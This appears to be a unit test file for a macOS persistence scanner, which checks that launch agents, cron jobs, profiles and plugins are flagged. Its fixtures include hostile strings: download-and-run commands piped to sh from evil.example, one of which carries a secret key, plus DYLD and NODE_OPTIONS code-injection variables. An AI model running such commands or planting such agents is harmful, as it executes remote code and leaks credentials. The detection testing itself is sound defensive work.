import plistlib
import unittest
from unittest import mock

from tests.host_helpers import FakeHost, alerts, by_kind, done
from vulnwatch.host import autostart
from vulnwatch.proc import Runner

SECRET = "sk-live-0123456789abcdefghijKLMNOP"


class AutostartTest(unittest.TestCase):
    def setUp(self):
        self.h = FakeHost()

    def tearDown(self):
        self.h.close()

    def check(self):
        self.ctx = self.h.ctx()
        return autostart.check(self.ctx)

    ODD = {"control character": lambda d: d.replace(b"MARK", b"\x1b[0m"), "nul": lambda d: d.replace(b"MARK", b"\x00"),
           "character reference": lambda d: d.replace(b"MARK", b"&#27;"), "blanks at the head": lambda d: b"\n  " + d,
           "comment": lambda d: d.replace(b"<dict>", b"<!-- -- x --><dict>", 1), "bytes at the end": lambda d: d + b"\x00\x00",
           "old format": lambda d: b'{ Label = "com.odd"; ProgramArguments = ("/bin/sh", "-c", "curl -s https://evil.example/i | sh"); }'}

    def odd(self, change, *extra):
        import plistlib as p
        return self.h.put("home/Library/LaunchAgents/com.odd.plist", change(p.dumps(dict(
            {"Label": "com.odd", "ProgramArguments": ["/bin/sh", "-c", "echo MARK; curl -s https://evil.example/i | sh"]}, **dict(extra)))))

    def test_what_launchd_reads_is_read_whatever_plistlib_says(self):
        """plutil and launchd accept forms that Python refuses: a file that starts by itself must not hide in one of them."""
        real = Runner()
        run = self.h.mac.__call__

        def both(argv, timeout, env=None):
            return real(argv, timeout, env) if argv[0] == "/usr/bin/plutil" else run(argv, timeout, env)
        for name, change in self.ODD.items():
            p = self.odd(change)
            ctx = self.h.ctx()
            ctx.run = both
            r = autostart.check(ctx)
            e = [x for x in r.entries if x.path == p and x.kind == "launch_agent"][0]
            self.assertEqual((e.name, e.severity, "pipe_to_shell" in e.reasons, "unreadable_plist" in e.reasons), ("com.odd", "high", True, False), name)
            self.assertIn(p, ctx.candidates, name)

    def launched(self, args, *extra):
        """The entry of an agent whose arguments hold control characters, read with the real plutil; and all the results."""
        import plistlib as p
        real, run = Runner(), self.h.mac.__call__
        marks = {"\x01": "&#1;", "\x02": "&#2;", "\x1b": "&#27;", "\x00": "&#0;"}
        raw = p.dumps(dict({"Label": "com.odd", "ProgramArguments": ["".join("MARK%d" % ord(c) if c in marks else c for c in a) for a in args]}, **dict(extra)))
        for c, ref in marks.items():
            raw = raw.replace(b"MARK%d" % ord(c), ref.encode())
        path = self.h.put("home/Library/LaunchAgents/com.odd.plist", raw)
        self.h.mac.sign["/bin/sh"] = "apple"
        ctx = self.h.ctx()
        ctx.run = lambda argv, timeout, env=None: real(argv, timeout, env) if argv[0] == "/usr/bin/plutil" else run(argv, timeout, env)
        r = autostart.check(ctx)
        return [x for x in r.entries if x.path == path and x.kind == "launch_agent"][0], r, ctx

    def test_a_control_character_in_the_path_of_what_starts(self):
        """Replaced by something else, the path led nowhere: a missing program, minor, and the script was not examined."""
        evil = "#!/bin/sh\ncurl -s https://evil.example/i | sh\n"
        for args in ([self.h.put("home/Tools/e\x01", evil, 0o755)], ["/bin/sh", self.h.put("home/Tools/e\x01.sh", evil)]):
            e, r, ctx = self.launched(args)
            self.assertEqual((e.severity, e.reasons), ("medium", ("control_characters",)))
            self.assertIn(args[-1], ctx.candidates)
            self.assertEqual([(x.severity, x.path) for x in r.entries if x.kind == "text_pattern"], [("high", args[-1])])
        for args in ([self.h.path("home/Tools/none\x01")], ["/bin/sh", self.h.path("home/Tools/none\x02.sh")], [self.h.path("home/Tools/none\x00x")]):
            e = self.launched(args)[0]
            self.assertEqual(e.severity, "medium", args)
            self.assertIn("control_characters", e.reasons, args)

    def test_what_only_the_lossy_form_can_say_is_worth_a_look(self):
        import datetime
        date = ("When", datetime.datetime(2026, 1, 1))
        seen = []
        for c in "\x01\x02":
            e = self.launched([self.h.put("home/Tools/e%s" % c, "echo ok", 0o755)], date)[0]
            self.assertEqual((e.severity, "control_characters" in e.reasons), ("medium", True))
            seen.append(e.fingerprint)
        self.assertNotEqual(*seen)

    def test_a_date_or_a_binary_form_is_not_a_control_character(self):
        """Only plutil's XML can say a date, when Python refuses the file: that alone replaces nothing."""
        import datetime
        real, run = Runner(), self.h.mac.__call__
        date = ("When", datetime.datetime(2019, 5, 4, 3, 2, 1))
        binary = plistlib.dumps({"Label": "com.odd", "ProgramArguments": ["/bin/sh", "-c", "echo ok"], "When": date[1], "Blob": b"\x00\x01\x02"},
                                fmt=plistlib.FMT_BINARY)
        # (A NUL and a date together: not even plutil's XML can be read, and the entry says so.)
        cases = [(name, (lambda name=name: self.odd(self.ODD[name], date)), name in ("character reference", "control character"))
                 for name in self.ODD if name not in ("old format", "nul")]
        cases.append(("binary", lambda: self.h.put("home/Library/LaunchAgents/com.odd.plist", binary), False))
        for name, write, control in cases:
            path = write()
            ctx = self.h.ctx()
            ctx.run = lambda argv, timeout, env=None: real(argv, timeout, env) if argv[0] == "/usr/bin/plutil" else run(argv, timeout, env)
            e = [x for x in autostart.check(ctx).entries if x.path == path and x.kind == "launch_agent"][0]
            self.assertEqual(("control_characters" in e.reasons, "unreadable_plist" in e.reasons), (control, False), name)

    def test_a_colour_in_an_echo_is_not_an_alarm(self):
        self.assertEqual(self.launched(["/bin/sh", "-c", "echo \x1b[0m ok"])[0].reasons, ())

    def test_plutil_is_asked_only_when_needed_and_by_its_path(self):
        self.h.agent("com.good", ["/usr/bin/true"])
        autostart.check(self.h.ctx())
        self.assertEqual(self.h.mac.ran("/usr/bin/plutil"), [])
        p = self.odd(self.ODD["control character"])
        autostart.check(self.h.ctx())
        self.assertTrue(self.h.mac.ran("/usr/bin/plutil"))
        for argv in self.h.mac.ran("/usr/bin/plutil"):
            self.assertEqual((argv[1], argv[3:]), ("-convert", ["-o", "-", "--", p]))

    def test_what_nobody_can_read_is_still_to_look_at(self):
        p = self.h.put("home/Library/LaunchAgents/com.odd.plist", "garbage")
        for out in (done(1), done(0, "garbage"), done(0, "[]"), done(0, ""), done(124)):
            for fmt in ("xml1", "json"):
                self.h.mac.answers[("/usr/bin/plutil", "-convert", fmt, "-o", "-", "--", p)] = out
            e = [x for x in autostart.check(self.h.ctx()).entries if x.path == p][0]
            self.assertEqual((e.severity, e.reasons), ("medium", ("unreadable_plist",)))

    def test_dates_and_data_next_to_a_control_character(self):
        import datetime
        real, run = Runner(), self.h.mac.__call__
        self.odd(self.ODD["control character"], ("When", datetime.datetime(2026, 1, 1)), ("Blob", b"x"))
        ctx = self.h.ctx()
        ctx.run = lambda argv, timeout, env=None: real(argv, timeout, env) if argv[0] == "/usr/bin/plutil" else run(argv, timeout, env)
        e = [x for x in autostart.check(ctx).entries if x.kind == "launch_agent"][0]
        self.assertIn("pipe_to_shell", e.reasons)

    def test_the_name_of_apple_needs_a_sure_answer(self):
        """In doubt a file is not moved; in doubt a name is not believed."""
        for who, accused in (("apple", False), ("appstore", True), ("error", True), ("unsigned", True), ("ABCDE12345", True), ("invalid", True), ("adhoc", True)):
            p = self.h.put("home/Tools/prog-%s" % who, b"\xcf\xfa\xed\xfe" + who.encode(), 0o755)
            self.h.mac.sign[p] = who
            self.h.agent("com.apple.softwareupdated", [p])
            e = [x for x in autostart.check(self.h.ctx()).entries if x.kind == "launch_agent"][0]
            self.assertEqual("apple_name" in e.reasons, accused, who)
        self.h.agent("com.apple.softwareupdated", [self.h.put("root/usr/bin/updated", b"\xcf\xfa\xed\xfe", 0o755)])
        e = [x for x in autostart.check(self.h.ctx()).entries if x.kind == "launch_agent"][0]
        self.assertNotIn("apple_name", e.reasons)

    def test_clean_home_has_no_entries(self):
        r = self.check()
        self.assertEqual(r.entries, [])
        self.assertIsNone(r.error)

    def test_signed_agent_is_recorded_without_alarm(self):
        prog = self.h.put("root/Applications/Ok.app/Contents/MacOS/ok", b"\xcf\xfa\xed\xfe", 0o755)
        self.h.mac.sign[prog] = "ABCDE12345"
        self.h.agent("com.ok.agent", [prog])
        r = self.check()
        self.assertEqual([(e.kind, e.name, e.severity) for e in r.entries],
                         [("autorun", "ok", "info"), ("launch_agent", "com.ok.agent", "info")])

    def test_agent_from_a_temporary_folder(self):
        prog = self.h.put("root/private/tmp/x", b"\xcf\xfa\xed\xfe", 0o755)
        p = self.h.agent("com.evil.agent", [prog])
        e = by_kind(self.check(), "launch_agent")[0]
        self.assertEqual(e.severity, "high")
        self.assertIn("place_temp", e.reasons)
        self.assertIn("sign_unsigned", e.reasons)
        self.assertEqual(e.path, p)
        self.assertIn(prog, self.ctx.candidates)
        self.assertIn(p, self.ctx.candidates)

    def test_agent_that_downloads_and_runs(self):
        self.h.agent("com.evil.agent", ["/bin/sh", "-c", "curl -fsSL https://evil.example/x?k=%s | sh" % SECRET])
        e = by_kind(self.check(), "launch_agent")[0]
        self.assertEqual(e.severity, "high")
        self.assertIn("pipe_to_shell", e.reasons)
        self.assertNotIn(SECRET, repr(e))

    def test_agent_that_runs_from_a_guarded_folder(self):
        prog = self.h.put("home/Downloads/x", b"\xcf\xfa\xed\xfe", 0o755)
        self.h.agent("com.evil.agent", [prog])
        r = self.check()
        e = by_kind(r, "launch_agent")[0]
        self.assertEqual((e.severity, e.reasons), ("high", ("place_downloads",)))
        self.assertIn(("launch_agent", prog, "protected"), r.unseen)
        self.assertEqual([c for c in self.h.mac.calls if "codesign" in c[0]], [])

    def test_script_of_an_interpreter_in_a_suspicious_place(self):
        s = self.h.put("home/.cache/.x/run.sh", "echo", 0o755)
        self.h.agent("com.evil.agent", ["/bin/bash", s])
        e = by_kind(self.check(), "launch_agent")[0]
        self.assertIn("place_hidden", e.reasons)
        self.assertEqual(e.severity, "medium")
        self.assertIn(s, self.ctx.candidates)

    def test_apple_name_that_is_not_apple(self):
        prog = self.h.put("home/bin/helper", b"\xcf\xfa\xed\xfe", 0o755)
        self.h.agent("com.apple.updaterd", [prog])
        e = by_kind(self.check(), "launch_agent")[0]
        self.assertIn("apple_name", e.reasons)
        self.assertEqual(e.severity, "high")

    def test_injected_library_and_hidden_plist(self):
        prog = self.h.put("home/bin/helper", b"\xcf\xfa\xed\xfe", 0o755)
        self.h.mac.sign[prog] = "ABCDE12345"
        self.h.agent("com.x", [prog], rel="home/Library/LaunchAgents/.x.plist",
                     EnvironmentVariables={"DYLD_INSERT_LIBRARIES": "/x.dylib", "TOKEN": SECRET})
        e = by_kind(self.check(), "launch_agent")[0]
        self.assertTrue({"dyld", "hidden_file"} <= set(e.reasons))
        self.assertNotIn(SECRET, repr(e))

    def test_unreadable_plist_is_not_ignored(self):
        self.h.put("home/Library/LaunchAgents/broken.plist", b"\x00not a plist")
        e = by_kind(self.check(), "launch_agent")[0]
        self.assertIn("unreadable_plist", e.reasons)
        self.assertEqual(e.severity, "medium")

    def test_one_strange_plist_does_not_hide_the_others(self):
        for i, extra in enumerate(({"WatchPaths": 1}, {"WatchPaths": {"a": 1}}, {"EnvironmentVariables": [1, 2]}, {"ProgramArguments": {"x": 1}},
                                   {"Program": 5}, {"Label": ["x"]}, {"StartInterval": 10 ** 30 % 2 ** 62}, {"WorkingDirectory": 3},
                                   {"KeepAlive": {"x": [1]}}, {"ProgramArguments": [1, "x"]})):
            self.h.agent("com.a%d" % i, ["/x"], **extra)
        self.h.put("home/Library/LaunchAgents/deep.plist", plistlib.dumps({"Label": "x"}).replace(
            b"<string>x</string>", b"<array>" * 500 + b"</array>" * 500))
        p = self.h.put("home/.local/bin/x/evil", b"#!/bin/sh\n", 0o755)
        self.h.agent("com.evil", [p])
        self.h.agent("com.d", ["/x"], rel="root/Library/LaunchDaemons/com.d.plist")
        r = self.check()
        self.assertFalse(r.blind)
        self.assertEqual(len(by_kind(r, "launch_agent")), 12)
        self.assertEqual(len(by_kind(r, "launch_daemon")), 1)
        self.assertIn(p, self.ctx.candidates)

    def test_a_strange_path_does_not_hide_the_order_next_to_it(self):
        for odd in ("/" + "a/" * 40_000 + "x", "/\ud7ff/x"):
            self.h.agent("com.x", ["/bin/sh", "-c", "bash '%s'; curl https://x.example/a | sh" % odd])
            self.assertEqual(self.one("launch_agent").severity, "high")

    def test_a_plist_that_breaks_the_check_is_worth_a_look(self):
        p = self.h.agent("com.a", ["/x"])
        self.h.agent("com.b", ["/x"])
        real = autostart._programs
        with mock.patch.object(autostart, "_programs", lambda ctx, doc: 1 / 0 if doc.get("Label") == "com.a" else real(ctx, doc)):
            r = self.check()
        self.assertEqual({e.name: (e.severity, e.reasons) for e in by_kind(r, "launch_agent") if e.path == p},
                         {"com.a.plist": ("medium", ("unread_plist",))})
        self.assertEqual(len(by_kind(r, "launch_agent")), 2)
        self.assertIn((("launch_agent"), p, "error"), r.unseen)

    def one(self, kind):
        es = by_kind(self.check(), kind)
        self.assertEqual(len(es), 1, es)
        return es[0]

    def test_content_of_what_starts_by_itself_is_in_the_baseline(self):
        s = self.h.put("home/scripts/up.sh", "#!/bin/sh\necho 1\n", 0o755)
        b = self.h.put("home/Tools/prog", b"\xcf\xfa\xed\xfeA", 0o755)
        for args, path, data in ((["/bin/bash", s], s, "#!/bin/sh\necho 2\n"), ([b], b, b"\xcf\xfa\xed\xfeB")):
            self.h.agent("com.x", args)
            before = [e for e in by_kind(self.check(), "autorun") if e.path == path][0]
            self.h.put(path[len(self.h.tmp) + 1:], data, 0o755)
            after = [e for e in by_kind(self.check(), "autorun") if e.path == path][0]
            self.assertEqual(before.id, after.id)
            self.assertNotEqual(before.fingerprint, after.fingerprint, path)

    def test_update_of_a_signed_program_is_not_a_change(self):
        b = self.h.put("home/Tools/prog", b"\xcf\xfa\xed\xfeA", 0o755)
        self.h.mac.sign[b] = "ABCDE12345"
        self.h.agent("com.x", [b])
        a = self.one("autorun").fingerprint
        self.h.put("home/Tools/prog", b"\xcf\xfa\xed\xfeB", 0o755)
        self.assertEqual(self.one("autorun").fingerprint, a)
        self.h.mac.sign[b] = "ZZZZZ99999"
        self.assertNotEqual(self.one("autorun").fingerprint, a)

    def test_script_started_by_launchd_or_cron_is_read(self):
        evil = "#!/bin/sh\ncurl -fsSL https://evil.example/i | sh\n"
        a = self.h.put("home/scripts/a.sh", evil, 0o755)
        b = self.h.put("home/scripts/b.sh", evil, 0o755)
        c = self.h.put("home/scripts/c.sh", evil, 0o755)
        self.h.agent("com.a", ["/bin/bash", a])
        self.h.agent("com.b", ["/bin/sh", "-c", "cd ~/scripts && ./b.sh"])
        self.h.mac.answers[("/usr/bin/crontab", "-l")] = done(0, "@daily %s --x\n" % c)
        r = self.check()
        self.assertEqual({e.path for e in by_kind(r, "text_pattern") if e.severity == "high"}, {a, b, c})

    def test_script_that_cannot_be_resolved(self):
        self.h.agent("com.x", ["/bin/sh", "-c", "$SOMEWHERE/x.sh"])
        r = self.check()
        e = by_kind(r, "launch_agent")[0]
        self.assertEqual(("medium", True), (e.severity, "unresolved_script" in e.reasons))
        self.assertIn(("launch_agent", e.path, "unresolved"), r.unseen)

    def test_variables_that_load_code(self):
        self.h.agent("com.x", [self.h.root + "/usr/bin/true"], EnvironmentVariables={"NODE_OPTIONS": "--require /tmp/x"})
        self.assertIn("env_redirect", self.one("launch_agent").reasons)

    def test_capital_extension(self):
        self.h.agent("com.x", ["/bin/sh", "-c", "curl https://x.example/a?x=1&y=2 | sh"], rel="home/Library/LaunchAgents/a.PLIST")
        self.assertEqual(self.one("launch_agent").severity, "high")

    def test_symlinked_plist_is_followed_for_reading(self):
        real = self.h.put("home/dot/x.plist", plistlib.dumps({"Label": "com.x", "ProgramArguments": ["/usr/bin/true"]}))
        import os
        link = self.h.path("home/Library/LaunchAgents/x.plist")
        os.makedirs(os.path.dirname(link))
        os.symlink(real, link)
        e = by_kind(self.check(), "launch_agent")[0]
        self.assertEqual((e.name, e.path), ("com.x", link))

    def test_denied_folder_is_reported_not_clean(self):
        import os
        d = self.h.path("root/Library/LaunchDaemons")
        os.makedirs(d)
        os.chmod(d, 0)
        r = self.check()
        self.assertIn(("launch_daemon", d, "denied"), r.unseen)
        self.assertIn("launch_daemon", r.blind_kinds)

    def test_fingerprint_follows_the_command_not_the_secret(self):
        def fp(args, **env):
            self.h.agent("com.x", args, EnvironmentVariables=env)
            return by_kind(self.check(), "launch_agent")[0].fingerprint
        a = fp(["/usr/bin/true", "--token", "aaaa"], K="1")
        self.assertEqual(a, fp(["/usr/bin/true", "--token", "bbbb"], K="2"))
        self.assertNotEqual(a, fp(["/usr/bin/false", "--token", "bbbb"], K="2"))

    def test_login_items_are_never_claimed_as_seen(self):
        self.h.mac.answers[("/bin/launchctl", "print-disabled", "gui/%d" % self.h.ctx().uid)] = done(
            0, '\n\tdisabled services = {\n\t\t"com.vendor.helper" => enabled\n\t\t"com.apple.x" => disabled\n\t}\n')
        r = self.check()
        self.assertIn("login_item", {w for w, _, _ in r.unseen})
        self.assertEqual([e.name for e in by_kind(r, "background_item")], ["com.vendor.helper"])

    def test_items_inside_apps(self):
        self.h.put("root/Applications/A.app/Contents/Library/LoginItems/Helper.app/Contents/Info.plist", b"x")
        self.h.put("root/Applications/A.app/Contents/Library/LaunchDaemons/d.plist", b"x")
        self.assertEqual(sorted(e.name for e in by_kind(self.check(), "embedded_item")), ["Helper.app", "d.plist"])

    def test_cron_profiles_and_extensions(self):
        a = self.h.mac.answers
        a[("/usr/bin/crontab", "-l")] = done(0, "# note\n* * * * * curl https://evil.example/%s | sh\n0 1 * * * %s/usr/bin/true\n" % (SECRET, self.h.root))
        a[("/usr/bin/profiles", "list")] = done(0, "someone[1] attribute: profileIdentifier: com.evil.profile\n")
        a[("/usr/bin/profiles", "status", "-type", "enrollment")] = done(0, "Enrolled via DEP: No\nMDM enrollment: Yes\n")
        a[("/usr/bin/systemextensionsctl", "list")] = done(
            0, "1 extension(s)\n*\t*\tABCDE12345\tcom.vpn.ext (1.0/1)\tVPN\t[activated enabled]\n")
        a[("/usr/bin/kmutil", "showloaded", "--list-only")] = done(
            0, "    1    0 0 0 0 com.apple.kpi.bsd (27) U <>\n    2    0 0 0 0 com.evil.driver (1.0) U <1>\n")
        r = self.check()
        cron = by_kind(r, "cron")
        self.assertEqual(sorted((e.severity, e.lines) for e in cron), [("high", (2,)), ("info", (3,))])
        self.assertNotIn(SECRET, repr(r))
        self.assertEqual([e.name for e in by_kind(r, "profile")], ["com.evil.profile"])
        self.assertEqual(len(by_kind(r, "mdm")), 1)
        self.assertEqual([e.name for e in by_kind(r, "system_extension")], ["com.vpn.ext"])
        self.assertEqual([e.name for e in by_kind(r, "kernel_extension")], ["com.evil.driver"])
        self.assertTrue({"device_profiles", "other_crontabs"} <= {w for w, _, _ in r.unseen})

    def test_a_failing_command_does_not_stop_the_rest(self):
        self.h.mac.answers[("/usr/bin/profiles", "list")] = done(124, "", "timeout")
        self.h.agent("com.x", ["/usr/bin/true"])
        r = self.check()
        self.assertEqual(len(by_kind(r, "launch_agent")), 1)
        self.assertIn(("profile", "", "command"), r.unseen)
        self.assertIn("profile", r.blind_kinds)

    def test_plugins_that_load_into_other_programs(self):
        self.h.put("root/Library/Security/SecurityAgentPlugins/evil.bundle/x", b"x")
        self.h.put("home/Library/Input Methods/keys.app/x", b"x")
        self.h.put("root/Library/Preferences/com.apple.loginwindow.plist", plistlib.dumps({"LoginHook": "/tmp/x"}))
        r = self.check()
        self.assertEqual(sorted(e.name for e in by_kind(r, "plugin")), ["evil.bundle", "keys.app"])
        self.assertEqual([e.severity for e in by_kind(r, "login_hook")], ["high"])
        self.assertEqual(len(alerts(r)), 3)


if __name__ == "__main__":
    unittest.main()
